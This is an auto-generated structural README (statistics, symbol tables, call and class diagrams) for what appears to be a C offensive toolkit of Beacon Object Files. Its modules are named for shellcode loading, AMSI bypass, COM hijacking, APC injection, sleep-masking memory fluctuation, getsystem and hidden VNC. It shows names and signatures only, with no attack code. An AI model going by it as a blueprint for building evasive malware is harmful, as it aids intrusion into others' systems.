# Polyglot Codebase Knowledge Graph

> Generated offline by **readmenator**. 10 files, 376 symbols, 22 imports. Supports C, C++, Python, Go, Rust, JS/TS, Java, C#, Shell, PHP, Dart, GDScript, Nim, ASM, Ruby, Swift, Kotlin, Scala, Lua, Elixir.
> No LLMs. No tokens. Pure static analysis. See more [here](https://github.com/grisuno/ReadMenator)

**Start here:** Statistics Dashboard for scope, God Nodes for blast radius, Architecture Reference for per-file API. Agents: prefer `readmenator-agent/INDEX.md` + `SYMBOLS.md`.

**Wiki:** prefer `readmenator-wiki/index.md` for progressive disclosure: one synthesis page per community, `connections.json` with EXTRACTED vs INFERRED confidence, `queries.md` log, `REPORT.md` audit.

**Confidence:** EXTRACTED = parsed from source, INFERRED = heuristic bridge, AMBIGUOUS = reported, never hidden. See `readmenator-wiki/REPORT.md`.

**Total Files Parsed:** 10 | **Total Symbols Extracted:** 376 | **Total Imports:** 22
 | **Resolved Imports:** 6

<!-- ranking_model: v1.0 | weights: {ppr:0.45,auth:0.2,test:0.15,doc:0.1,fresh:0.1} | alpha:0.85 | commit:4bc2d22 | date:2026-07-18 -->


## Table of Contents

1. [Statistics Dashboard](#statistics-dashboard)
2. [Architectural Layers](#architectural-layers)
3. [Architecture Overview](#architecture-overview)
4. [Execution Flows](#execution-flows)
5. [Ranked Context](#ranked-context)
6. [God Nodes](#god-nodes)
7. [Community Analysis](#community-analysis)
8. [Suggested Questions](#suggested-questions)
9. [Force-Graph Explorer](#force-graph-explorer)
10. [Corpus Analytics](#corpus-analytics)
11. [Hotspot Analysis](#hotspot-analysis)
12. [Change Impact Analysis](#change-impact-analysis)
13. [Suggested Linting Rules](#suggested-linting-rules)
14. [Dataflow Analysis](#dataflow-analysis)
15. [Concept Graph](#concept-graph)
16. [Orphans](#orphans)
17. [Query Recipes](#query-recipes)
18. [Structural Knowledge Map](#structural-knowledge-map)
19. [UML Class Diagram](#uml-class-diagram)
20. [Code Property Graph](#code-property-graph)
21. [Architecture Reference](#architecture-reference)
    - [C (8 files)](#c-8-files)
    - [H (1 files)](#h-1-files)
    - [SH (1 files)](#sh-1-files)

---

## Statistics Dashboard

| Metric | Value |
|--------|-------|
| Total Files | 10 |
| Total Symbols | 376 |
| Total Imports | 22 |
| Call Edges | 0 |
| Inheritance Edges | 0 |
| Languages | 3 |
| Avg Symbols/File | 37.6 |
| Avg Imports/File | 2.2 |
| Resolved Imports | 6 |

### Top Files by Import Count (Fan-Out)

| File | Imports | Symbols | Language |
|------|---------|---------|----------|
| `loader2.c` | 7 | 17 | c |
| `desktop_vnc.c` | 2 | 74 | c |
| `getsystem.c` | 2 | 10 | c |
| `iat_resolve.c` | 2 | 67 | c |
| `loader.c` | 2 | 65 | c |
| `loader_fluc.c` | 2 | 85 | c |
| `shellcodeloader.c` | 2 | 41 | c |
| `sudo.c` | 2 | 13 | c |
| `beacon.h` | 1 | 4 | h |

### Top Files by Imported-By Count (Fan-In)

| File | Imported By | Symbols | Language |
|------|-------------|---------|----------|
| `beacon.h` | 6 | 4 | h |

---

## Architectural Layers

Auto-detected from path patterns, naming conventions, and imported frameworks.

| Layer | Files |
|-------|-------|
| utility | 10 |

### utility

- `beacon.h` (h, 4 symbols)
- `build.sh` (sh, 0 symbols)
- `desktop_vnc.c` (c, 74 symbols)
- `loader2.c` (c, 17 symbols)
- `getsystem.c` (c, 10 symbols)
- `iat_resolve.c` (c, 67 symbols)
- `loader.c` (c, 65 symbols)
- `loader_fluc.c` (c, 85 symbols)
- `shellcodeloader.c` (c, 41 symbols)
- `sudo.c` (c, 13 symbols)

---

## Architecture Overview

3 components stacked in 1 dependency tiers (weighted Eades-Lin-Smyth ordering: arrows point from dependent to dependency, top to bottom). Labels are import counts, thick arrows the top quartile; 0 transitively implied edges are omitted. Dashed red arrows are upward dependencies: the smallest set of imports that closes every cycle and breaks the layering. Cyan components hold entry points. Interactive version: `readmenator-apidocs/index.html#/flows`.

```mermaid
flowchart TB
    classDef default fill:#111827,stroke:#38bdf8,color:#e5e7eb;
    subgraph lane_0["Tier 1"]
        direction LR
        n_d_experiments["experiments<br/>1 files, 17 symbols<br/>Core / utility"]:::default
        n_d__root_["(root)<br/>2 files, 74 symbols<br/>Core / utility"]:::default
        n_c0["root<br/>7 files, 285 symbols<br/>Core / utility"]:::default
    end
```

---

## Execution Flows

Entry points are scored from `__main__` guards, `main` functions, entry-style names and files, and call-graph sources. Each flow walks resolved calls in call-site order (depth <= 4, <= 40 steps); numbers give the call order, dashed arrows revisit an already expanded callee, red arrows are recursion. Interactive version with zoom and per-node docs: `readmenator-apidocs/index.html#/flows`.

### `loader2.main`

`experiments/loader2.c:489`, score 11: `main` in a compiled-language file; entry-style name `main`.

Call tree:

```mermaid
flowchart LR
    classDef default fill:#111827,stroke:#38bdf8,color:#e5e7eb;
    classDef entry fill:#0e7490,stroke:#22d3ee,color:#ecfeff,stroke-width:2px;
    n_experiments_loader2_c__main["loader2.main<br/>=============== MAIN APPLICATION - FULLY CORR...<br/>loader2.c:489"]:::entry
    n_experiments_loader2_c__EnhancedMemoryFluctuationWithAdvancedVEH["loader2.EnhancedMemoryFluctuationWithAdvancedVEH<br/>=============== ENHANCED MEMORY FLUCTUATION =...<br/>loader2.c:433"]:::default
    n_experiments_loader2_c__EnhancedAMSIBypass["loader2.EnhancedAMSIBypass<br/>=============== ENHANCED AMSI BYPASS ========...<br/>loader2.c:391"]:::default
    n_experiments_loader2_c__IsMemoryReadableSafe["loader2.IsMemoryReadableSafe<br/>=============== SAFE MEMORY VALIDATION ======...<br/>loader2.c:105"]:::default
    n_experiments_loader2_c__FunctionalCOMHijack["loader2.FunctionalCOMHijack<br/>=============== FUNCTIONAL COM HIJACKING WITH...<br/>loader2.c:238"]:::default
    n_experiments_loader2_c__CorrectedAPCBasedInjection["loader2.CorrectedAPCBasedInjection<br/>=============== CORRECTED APC-BASED INJECTION...<br/>loader2.c:140"]:::default
    n_experiments_loader2_c__main -.->|"recursion"| n_experiments_loader2_c__main
    n_experiments_loader2_c__main -->|"1"| n_experiments_loader2_c__EnhancedMemoryFluctuationWithAdvancedVEH
    n_experiments_loader2_c__main -->|"2"| n_experiments_loader2_c__EnhancedAMSIBypass
    n_experiments_loader2_c__EnhancedAMSIBypass -->|"1"| n_experiments_loader2_c__IsMemoryReadableSafe
    n_experiments_loader2_c__main -->|"3"| n_experiments_loader2_c__FunctionalCOMHijack
    n_experiments_loader2_c__main -->|"4"| n_experiments_loader2_c__CorrectedAPCBasedInjection
    linkStyle 0 stroke:#f87171,stroke-width:2px;
```

---

## Ranked Context

Files ranked by composite score for the current query context. The ranking combines Personalized PageRank (query relevance), global authority, test coverage, documentation coverage, and code freshness. Model: v1.0.

| Rank | File | Composite | PPR | Authority | Test | Doc |
|------|------|-----------|-----|-----------|------|-----|
| 1 | `beacon.h` | 0.3277 | 0.5041 | 0.5041 | 0.00 | 0.00 |
| 2 | `shellcodeloader.c` | 0.0830 | 0.0826 | 0.0826 | 0.00 | 0.29 |
| 3 | `getsystem.c` | 0.0737 | 0.0826 | 0.0826 | 0.00 | 0.20 |
| 4 | `loader.c` | 0.0722 | 0.0826 | 0.0826 | 0.00 | 0.18 |
| 5 | `sudo.c` | 0.0691 | 0.0826 | 0.0826 | 0.00 | 0.15 |
| 6 | `loader_fluc.c` | 0.0667 | 0.0826 | 0.0826 | 0.00 | 0.13 |
| 7 | `iat_resolve.c` | 0.0537 | 0.0826 | 0.0826 | 0.00 | 0.00 |
| 8 | `loader2.c` | 0.0412 | 0.0000 | 0.0000 | 0.00 | 0.41 |
| 9 | `build.sh` | 0.0000 | 0.0000 | 0.0000 | 0.00 | 0.00 |
| 10 | `desktop_vnc.c` | 0.0000 | 0.0000 | 0.0000 | 0.00 | 0.00 |

---

## God Nodes

Most architecturally central files ranked by combined import/export degree and symbol richness.

| File | Score | Connections | PageRank |
|------|-------|-------------|----------|
| `beacon.h` | 12.4 | | 0.5041 |
| `loader_fluc.c` | 10.5 | | 0.0826 |
| `iat_resolve.c` | 8.7 | | 0.0826 |
| `loader.c` | 8.5 | | 0.0826 |
| `desktop_vnc.c` | 7.4 | | 0.0000 |
| `shellcodeloader.c` | 6.1 | | 0.0826 |
| `sudo.c` | 3.3 | | 0.0826 |
| `getsystem.c` | 3.0 | | 0.0826 |
| `loader2.c` | 1.7 | | 0.0000 |
| `build.sh` | 0.0 | | 0.0000 |

---

## Community Analysis

Files grouped by import-based community detection. Cohesion measures how tightly connected each community is internally.

### root (Cohesion: 1.00)

**7 files** in this community:

- `beacon.h` (h, 4 symbols)
- `getsystem.c` (c, 10 symbols)
- `iat_resolve.c` (c, 67 symbols)
- `loader.c` (c, 65 symbols)
- `loader_fluc.c` (c, 85 symbols)
- `shellcodeloader.c` (c, 41 symbols)
- `sudo.c` (c, 13 symbols)

---

## Suggested Questions

Auto-generated exploration prompts based on graph structure:

- What does beacon.h depend on, and what depends on it? (6 connections)
- What does loader_fluc.c depend on, and what depends on it? (1 connections)
- What does iat_resolve.c depend on, and what depends on it? (1 connections)
- How are the 7 files in 'root' related to each other?
- What is datap in beacon.h and how is it used?

---

## Force-Graph Explorer

Heterogeneous explorer payload (files, communities, layers, externals) rendered with force-graph physics, stable family colors, log2 node sizing, and convex-hull community overlays. Open `readmenator-maps/graph-force.html` (linked from the maps gallery) or run `explorer`.

- Nodes: 20 (community: 1, external: 8, file: 10, layer: 1)
- Edges: 45

---

## Corpus Analytics

Attribution funnel and distributions for the explorer dashboard.

- Files: 10 | With symbols: 9 | Attributed: 7 | God nodes: 10 | Symbols: 376

- Layer `utility`: 10 files

- Language `c`: 8 files
- Language `h`: 1 files
- Language `sh`: 1 files

---

## Hotspot Analysis

Files ranked by combined complexity (symbol count) and centrality (connection count). High-scoring files are architecturally critical and may need refactoring attention.

| File | Complexity | Centrality | Combined | Symbols | Connections |
|------|-----------|------------|----------|---------|-------------|
| `beacon.h` | 0.047 | 1.000 | 0.619 | 4 | 13 |
| `shellcodeloader.c` | 0.482 | 0.231 | 0.331 | 41 | 3 |
| `getsystem.c` | 0.118 | 0.231 | 0.185 | 10 | 3 |
| `loader.c` | 0.765 | 0.231 | 0.444 | 65 | 3 |
| `sudo.c` | 0.153 | 0.231 | 0.200 | 13 | 3 |
| `loader_fluc.c` | 1.000 | 0.231 | 0.538 | 85 | 3 |
| `iat_resolve.c` | 0.788 | 0.231 | 0.454 | 67 | 3 |
| `loader2.c` | 0.200 | 0.538 | 0.403 | 17 | 7 |
| `build.sh` | 0.000 | 0.000 | 0.000 | 0 | 0 |
| `desktop_vnc.c` | 0.871 | 0.154 | 0.441 | 74 | 2 |

---

## Dataflow Analysis

Procedural intra-function dataflow findings (zero tokens, regex-based heuristics, all INFERRED). Each lead is grounded at file:line for manual review.

**5 findings** (DEAD_STORE: 4, UNCHECKED_ALLOC: 1).

| File | Function | Line | Kind | Variable | Description |
|------|----------|------|------|----------|-------------|
| `desktop_vnc.c` | `random_challenge` | 674 | `DEAD_STORE` | `adv` | `adv` assigned at line 674 but never read afterwards. |
| `desktop_vnc.c` | `serve_client` | 975 | `DEAD_STORE` | `do_ioctl` | `do_ioctl` assigned at line 975 but never read afterwards. |
| `experiments/loader2.c` | `EnhancedMemoryFluctuationWithAdvancedVEH` | 447 | `UNCHECKED_ALLOC` | `xor_key` | Result of allocator stored in `xor_key` is never checked against NULL. |
| `iat_resolve.c` | `load_exports` | 206 | `DEAD_STORE` | `exp_size` | `exp_size` assigned at line 206 but never read afterwards. |
| `shellcodeloader.c` | `go` | 611 | `DEAD_STORE` | `wi` | `wi` assigned at line 611 but never read afterwards. |

---

## Concept Graph

Semantic second-brain layer: nouns are concept nodes, verbs are edges. Each noun maps atomically to a file set (EXTRACTED); each verb aggregates structural imports, calls, and inherits into consumes, invokes, extends, depends_on, or bridges (INFERRED).

**50 concepts, 98 relations.**

| Concept | Files | Mentions |
|---------|-------|----------|
| `imp` | 7 | 54 |
| `get` | 7 | 27 |
| `handle` | 7 | 13 |
| `load` | 7 | 9 |
| `lean` | 7 | 8 |
| `mean` | 7 | 8 |
| `win32` | 7 | 8 |
| `proc` | 6 | 8 |
| `address` | 6 | 7 |
| `library` | 6 | 7 |
| `name` | 5 | 9 |
| `parse` | 5 | 7 |
| `args` | 5 | 6 |
| `module` | 4 | 13 |
| `default` | 4 | 8 |
| `process` | 4 | 7 |
| `close` | 4 | 5 |
| `define` | 4 | 5 |
| `stricmp` | 4 | 5 |
| `accept` | 4 | 4 |
| `bypass` | 4 | 4 |
| `long` | 4 | 4 |
| `request` | 4 | 4 |
| `winhttp` | 3 | 21 |
| `data` | 3 | 10 |
| `proxy` | 3 | 9 |
| `memory` | 3 | 8 |
| `loader` | 3 | 7 |
| `build` | 3 | 6 |
| `iat` | 3 | 6 |

### Verb Edges

| Source | Verb | Target | Strength | Evidence |
|--------|------|--------|----------|----------|
| `get` | `consumes` | `beacon` | 1.00 | 6 |
| `get` | `depends_on` | `beacon` | 1.00 | 6 |
| `handle` | `consumes` | `beacon` | 1.00 | 6 |
| `handle` | `depends_on` | `beacon` | 1.00 | 6 |
| `imp` | `consumes` | `beacon` | 1.00 | 6 |
| `imp` | `depends_on` | `beacon` | 1.00 | 6 |
| `lean` | `consumes` | `beacon` | 1.00 | 6 |
| `lean` | `depends_on` | `beacon` | 1.00 | 6 |
| `load` | `consumes` | `beacon` | 1.00 | 6 |
| `load` | `depends_on` | `beacon` | 1.00 | 6 |
| `mean` | `consumes` | `beacon` | 1.00 | 6 |
| `mean` | `depends_on` | `beacon` | 1.00 | 6 |
| `win32` | `consumes` | `beacon` | 1.00 | 6 |
| `win32` | `depends_on` | `beacon` | 1.00 | 6 |
| `address` | `consumes` | `beacon` | 0.83 | 5 |
| `address` | `depends_on` | `beacon` | 0.83 | 5 |
| `args` | `consumes` | `beacon` | 0.83 | 5 |
| `args` | `depends_on` | `beacon` | 0.83 | 5 |
| `library` | `consumes` | `beacon` | 0.83 | 5 |
| `library` | `depends_on` | `beacon` | 0.83 | 5 |
| `proc` | `consumes` | `beacon` | 0.83 | 5 |
| `proc` | `depends_on` | `beacon` | 0.83 | 5 |
| `define` | `consumes` | `beacon` | 0.67 | 4 |
| `define` | `depends_on` | `beacon` | 0.67 | 4 |
| `name` | `consumes` | `beacon` | 0.67 | 4 |
| `name` | `depends_on` | `beacon` | 0.67 | 4 |
| `parse` | `consumes` | `beacon` | 0.67 | 4 |
| `parse` | `depends_on` | `beacon` | 0.67 | 4 |
| `request` | `consumes` | `beacon` | 0.67 | 4 |
| `request` | `depends_on` | `beacon` | 0.67 | 4 |

### Dialectic Prompts

- Thesis: `accept` centralizes 4 files; Antithesis: `access` pulls 3 files with 3 shared (Jaccard 0.75); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 4 files; Antithesis: `additional` pulls 3 files with 3 shared (Jaccard 0.75); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 4 files; Antithesis: `address` pulls 6 files with 4 shared (Jaccard 0.67); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 4 files; Antithesis: `args` pulls 5 files with 3 shared (Jaccard 0.50); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 4 files; Antithesis: `beacon` pulls 3 files with 2 shared (Jaccard 0.40); Synthesis: should they merge, split by layer, or keep `consumes` explicit?
- Thesis: `accept` centralizes 4 files; Antithesis: `bof` pulls 3 files with 3 shared (Jaccard 0.75); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 4 files; Antithesis: `build` pulls 3 files with 2 shared (Jaccard 0.40); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 4 files; Antithesis: `bypass` pulls 4 files with 3 shared (Jaccard 0.60); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 4 files; Antithesis: `close` pulls 4 files with 2 shared (Jaccard 0.33); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 4 files; Antithesis: `current` pulls 3 files with 3 shared (Jaccard 0.75); Synthesis: should they merge, split by layer, or keep `bridges` explicit?

---

## Change Impact Analysis

Files sorted by how many other files would be affected if they changed. High-impact files should be changed with caution.

| File | Direct Dependents | Transitive Dependents | Total Impact |
|------|------------------|----------------------|--------------|
| `beacon.h` | 6 | 0 | 6 |
| `build.sh` | 0 | 0 | 0 |
| `desktop_vnc.c` | 0 | 0 | 0 |
| `loader2.c` | 0 | 0 | 0 |
| `getsystem.c` | 0 | 0 | 0 |
| `iat_resolve.c` | 0 | 0 | 0 |
| `loader.c` | 0 | 0 | 0 |
| `loader_fluc.c` | 0 | 0 | 0 |
| `shellcodeloader.c` | 0 | 0 | 0 |
| `sudo.c` | 0 | 0 | 0 |

---

## Suggested Linting Rules

Automatically suggested linting and security rules based on patterns detected in the codebase. These can be exported as Semgrep rules using the `--export-rules` flag.

| Rule ID | Severity | Description | Language | Matches |
|---------|----------|-------------|----------|---------|
| `RM001` | info | Large number of functions in c: 149 total | c | 149 |

---

## Orphans

Files with no documentation or low connectivity. These are candidates for documentation investment or cleanup.

- `beacon.h` (4 symbols, no doc)
- `iat_resolve.c` (67 symbols, no doc)
- `build.sh` (0 symbols, no doc)
- `desktop_vnc.c` (74 symbols, no doc)

---

## Query Recipes

Example queries you can run against this knowledge base using the ranking engine:

```
# Find files most relevant to a concept
readmenator query "Where is the import resolver implemented?"

# Rank files by relevance to a topic
readmenator query "How does documentation generation work?"

# Explain why a file ranks highly
readmenator query "explain readmenator/_documentation.py"

# Trace dependency paths with ranked context
readmenator query "path from CLI to exporter"
```

The ranking model uses the following signals:

- **Personalized PageRank** (45% weight): query-specific relevance via seed propagation
- **Global Authority** (20% weight): structural importance via standard PageRank
- **Test Coverage** (15% weight): fraction of symbols referenced in test files
- **Doc Coverage** (10% weight): presence of docstrings and file-level docs
- **Freshness** (10% weight): recent modification activity

Results include score decomposition and justification paths for each ranked item.

---

## Structural Knowledge Map

```mermaid
graph LR
    classDef mod fill:#1e1e1e,stroke:#ff6666,stroke-width:2px,color:#fff;
    classDef cls fill:#2d2d2d,stroke:#4ec9b0,stroke-width:2px,color:#fff;
    classDef fn fill:#333,stroke:#dcdcaa,stroke-width:1px,color:#dcdcaa;
    classDef ext fill:#111,stroke:#666,stroke-dasharray:5 5,color:#aaa;
    experiments_loader2_c["loader2.c (c)"]
    class experiments_loader2_c mod;
    experiments_loader2_c_IsMemoryReadableSafe["IsMemoryReadableSafe"]
    class experiments_loader2_c_IsMemoryReadableSafe fn;
    experiments_loader2_c --> experiments_loader2_c_IsMemoryReadableSafe
    experiments_loader2_c_CorrectedAPCBasedInjection["CorrectedAPCBasedInjection"]
    class experiments_loader2_c_CorrectedAPCBasedInjection fn;
    experiments_loader2_c --> experiments_loader2_c_CorrectedAPCBasedInjection
    experiments_loader2_c_FunctionalCOMHijack["FunctionalCOMHijack"]
    class experiments_loader2_c_FunctionalCOMHijack fn;
    experiments_loader2_c --> experiments_loader2_c_FunctionalCOMHijack
    experiments_loader2_c_EnhancedVectoredExceptionHandler["EnhancedVectoredExceptionHandler"]
    class experiments_loader2_c_EnhancedVectoredExceptionHandler fn;
    experiments_loader2_c --> experiments_loader2_c_EnhancedVectoredExceptionHandler
    experiments_loader2_c_EnhancedAMSIBypass["EnhancedAMSIBypass"]
    class experiments_loader2_c_EnhancedAMSIBypass fn;
    experiments_loader2_c --> experiments_loader2_c_EnhancedAMSIBypass
    subgraph community_0 ["root"]
    loader_fluc_c["loader_fluc.c (c)"]
    class loader_fluc_c mod;
    iat_resolve_c["iat_resolve.c (c)"]
    class iat_resolve_c mod;
    loader_c["loader.c (c)"]
    class loader_c mod;
    shellcodeloader_c["shellcodeloader.c (c)"]
    class shellcodeloader_c mod;
    sudo_c["sudo.c (c)"]
    class sudo_c mod;
    getsystem_c["getsystem.c (c)"]
    class getsystem_c mod;
    desktop_vnc_c["desktop_vnc.c (c)"]
    class desktop_vnc_c mod;
    beacon_h["beacon.h (h)"]
    class beacon_h mod;
    build_sh["build.sh (sh)"]
    class build_sh mod;
    end
    loader_fluc_c ~~~ beacon_h
    getsystem_c -- resolved_imports --> beacon_h
    iat_resolve_c -- resolved_imports --> beacon_h
    loader_c -- resolved_imports --> beacon_h
    loader_fluc_c -- resolved_imports --> beacon_h
    shellcodeloader_c -- resolved_imports --> beacon_h
    sudo_c -- resolved_imports --> beacon_h
    ext_windows_h["windows.h"]
    class ext_windows_h ext;
    beacon_h -.->|imports| ext_windows_h
    ext_winsock2_h["winsock2.h"]
    class ext_winsock2_h ext;
    desktop_vnc_c -.->|imports| ext_winsock2_h
    desktop_vnc_c -.->|imports| ext_windows_h
    experiments_loader2_c -.->|imports| ext_windows_h
    ext_wininet_h["wininet.h"]
    class ext_wininet_h ext;
    experiments_loader2_c -.->|imports| ext_wininet_h
    ext_stdio_h["stdio.h"]
    class ext_stdio_h ext;
    experiments_loader2_c -.->|imports| ext_stdio_h
    ext_stdlib_h["stdlib.h"]
    class ext_stdlib_h ext;
    experiments_loader2_c -.->|imports| ext_stdlib_h
    ext_string_h["string.h"]
    class ext_string_h ext;
    experiments_loader2_c -.->|imports| ext_string_h
    ext_process_h["process.h"]
    class ext_process_h ext;
    experiments_loader2_c -.->|imports| ext_process_h
    ext_tlhelp32_h["tlhelp32.h"]
    class ext_tlhelp32_h ext;
    experiments_loader2_c -.->|imports| ext_tlhelp32_h
    getsystem_c -.->|imports| ext_windows_h
    ext_beacon_h["beacon.h"]
    class ext_beacon_h ext;
    getsystem_c -.->|imports| ext_beacon_h
    iat_resolve_c -.->|imports| ext_windows_h
    iat_resolve_c -.->|imports| ext_beacon_h
    loader_c -.->|imports| ext_windows_h
    loader_c -.->|imports| ext_beacon_h
    loader_fluc_c -.->|imports| ext_windows_h
    loader_fluc_c -.->|imports| ext_beacon_h
    shellcodeloader_c -.->|imports| ext_windows_h
    shellcodeloader_c -.->|imports| ext_beacon_h
    sudo_c -.->|imports| ext_windows_h
    sudo_c -.->|imports| ext_beacon_h
```

---

## UML Class Diagram

Auto-generated Mermaid class diagrams from parsed class-level symbols, split into groups of at most 6 classes so each diagram stays readable. Per-module class diagrams with exact members live in `readmenator-apidocs/modules/`.

#### `beacon.h`, `desktop_vnc.c`, `getsystem.c`, `iat_resolve.c`

```mermaid
classDiagram
  direction LR
  class beacon_h_datap {
    <<struct>>
  }
  class desktop_vnc_c_api_t {
    <<struct>>
    +heap_get(SIZE_T size)
    +heap_drop(void *ptr)
    +memzero(void *dst, SIZE_T len)
    +close_handle(HANDLE handle)
    +rows_differ(const unsigned short *a, const unsigned short *b, int words)
    +load_module(const char *name)
    +proc_addr(void *module, const char *name)
    +fill_api(api_t *api)
    +b64_encode(const unsigned char *src, int len, char *dst, int *out_len)
    +emit_b64(const unsigned char *data, int len, const char *header)
  }
  class desktop_vnc_c_vnc_ctx_t {
    <<struct>>
    +heap_get(SIZE_T size)
    +heap_drop(void *ptr)
    +memzero(void *dst, SIZE_T len)
    +close_handle(HANDLE handle)
    +rows_differ(const unsigned short *a, const unsigned short *b, int words)
    +load_module(const char *name)
    +proc_addr(void *module, const char *name)
    +fill_api(api_t *api)
    +b64_encode(const unsigned char *src, int len, char *dst, int *out_len)
    +emit_b64(const unsigned char *data, int len, const char *header)
  }
  class getsystem_c_tagPROCESSENTRY32 {
    <<struct>>
    +my_stricmp(const char* s1, const char* s2)
    +enable_debug_privilege(HMODULE hAdvapi32, HMODULE hKernel32,
                        ...
    +go(char *args, int alen)
  }
  class iat_resolve_c_exports_t {
    <<struct>>
    +fold_eq(const char *a, const char *b)
    +all_digits(const char *s)
    +parse_u64(const char *s)
    +parse_hex(const char *s)
    +diag_name(int code)
    +starts_with_ci(const char *s, const char *prefix)
    +validated_nt(unsigned long long mod)
    +load_exports(unsigned long long mod, exports_t *e, int *diag)
    +lookup_name_rva(const exports_t *e, const char *name)
    +lookup_ordinal_rva(const exports_t *e, unsigned int ord)
  }
  class iat_resolve_c_resolve_state_t {
    <<struct>>
    +fold_eq(const char *a, const char *b)
    +all_digits(const char *s)
    +parse_u64(const char *s)
    +parse_hex(const char *s)
    +diag_name(int code)
    +starts_with_ci(const char *s, const char *prefix)
    +validated_nt(unsigned long long mod)
    +load_exports(unsigned long long mod, exports_t *e, int *diag)
    +lookup_name_rva(const exports_t *e, const char *name)
    +lookup_ordinal_rva(const exports_t *e, unsigned int ord)
  }
  getsystem_c_tagPROCESSENTRY32 --> beacon_h_datap : uses
  iat_resolve_c_exports_t --> beacon_h_datap : uses
  iat_resolve_c_resolve_state_t --> beacon_h_datap : uses
```

#### `loader.c`

```mermaid
classDiagram
  direction LR
  class loader_c__BASE_RELOCATION_ENTRY {
    <<struct>>
    +my_stricmp(const char *s1, const char *s2)
    +my_memcpy(void* dst, const void* src, size_t len)
    +emit_mov_rax_imm64(unsigned char* p, unsigned long long v)
    +emit_ret(unsigned char* p)
    +emit_mov_rcx_imm64(unsigned char* p, unsigned long long v)
    +emit_mov_rdx_imm64(unsigned char* p, unsigned long long v)
    +emit_mov_r8_imm64(unsigned char* p, unsigned long long v)
    +emit_mov_dword_rcx_imm32(unsigned char* p, unsigned int v)
    +emit_mov_ptr_rdx_rax(unsigned char* p)
    +emit_xor_eax_eax(unsigned char* p)
  }
  class loader_c__MODULEINFO {
    <<struct>>
    +my_stricmp(const char *s1, const char *s2)
    +my_memcpy(void* dst, const void* src, size_t len)
    +emit_mov_rax_imm64(unsigned char* p, unsigned long long v)
    +emit_ret(unsigned char* p)
    +emit_mov_rcx_imm64(unsigned char* p, unsigned long long v)
    +emit_mov_rdx_imm64(unsigned char* p, unsigned long long v)
    +emit_mov_r8_imm64(unsigned char* p, unsigned long long v)
    +emit_mov_dword_rcx_imm32(unsigned char* p, unsigned int v)
    +emit_mov_ptr_rdx_rax(unsigned char* p)
    +emit_xor_eax_eax(unsigned char* p)
  }
  class loader_c_DATA {
    <<struct>>
    +my_stricmp(const char *s1, const char *s2)
    +my_memcpy(void* dst, const void* src, size_t len)
    +emit_mov_rax_imm64(unsigned char* p, unsigned long long v)
    +emit_ret(unsigned char* p)
    +emit_mov_rcx_imm64(unsigned char* p, unsigned long long v)
    +emit_mov_rdx_imm64(unsigned char* p, unsigned long long v)
    +emit_mov_r8_imm64(unsigned char* p, unsigned long long v)
    +emit_mov_dword_rcx_imm32(unsigned char* p, unsigned int v)
    +emit_mov_ptr_rdx_rax(unsigned char* p)
    +emit_xor_eax_eax(unsigned char* p)
  }
```

#### `loader_fluc.c`

```mermaid
classDiagram
  direction LR
  class loader_fluc_c__MODULEINFO {
    <<struct>>
    +my_memcpy(void* d, const void* s, SIZE_T n)
    +my_stricmp(const char* a, const char* b)
    +VEH(PEXCEPTION_POINTERS p)
    +InstallHook(BYTE* target, LPVOID hook, BYTE* backup)
    +RemoveHook(BYTE* target, BYTE* backup)
    +flux_encrypt(void)
    +flux_decrypt(void)
    +HookedSleep(DWORD ms)
    +GetNTHeaders(char* pe_buffer)
    +GetPEDirectory(PVOID pe_buffer, size_t dir_id)
  }
  class loader_fluc_c_DATA {
    <<struct>>
    +my_memcpy(void* d, const void* s, SIZE_T n)
    +my_stricmp(const char* a, const char* b)
    +VEH(PEXCEPTION_POINTERS p)
    +InstallHook(BYTE* target, LPVOID hook, BYTE* backup)
    +RemoveHook(BYTE* target, BYTE* backup)
    +flux_encrypt(void)
    +flux_decrypt(void)
    +HookedSleep(DWORD ms)
    +GetNTHeaders(char* pe_buffer)
    +GetPEDirectory(PVOID pe_buffer, size_t dir_id)
  }
  class loader_fluc_c_SLEEP_HOOK {
    <<struct>>
    +my_memcpy(void* d, const void* s, SIZE_T n)
    +my_stricmp(const char* a, const char* b)
    +VEH(PEXCEPTION_POINTERS p)
    +InstallHook(BYTE* target, LPVOID hook, BYTE* backup)
    +RemoveHook(BYTE* target, BYTE* backup)
    +flux_encrypt(void)
    +flux_decrypt(void)
    +HookedSleep(DWORD ms)
    +GetNTHeaders(char* pe_buffer)
    +GetPEDirectory(PVOID pe_buffer, size_t dir_id)
  }
  class loader_fluc_c_FLUX_CTX {
    <<struct>>
    +my_memcpy(void* d, const void* s, SIZE_T n)
    +my_stricmp(const char* a, const char* b)
    +VEH(PEXCEPTION_POINTERS p)
    +InstallHook(BYTE* target, LPVOID hook, BYTE* backup)
    +RemoveHook(BYTE* target, BYTE* backup)
    +flux_encrypt(void)
    +flux_decrypt(void)
    +HookedSleep(DWORD ms)
    +GetNTHeaders(char* pe_buffer)
    +GetPEDirectory(PVOID pe_buffer, size_t dir_id)
  }
```

#### `shellcodeloader.c`

```mermaid
classDiagram
  direction LR
  class shellcodeloader_c__CLIENT_ID {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +find_syscall_gadget(HMODULE mod)
  }
  class shellcodeloader_c__UNICODE_STRING {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
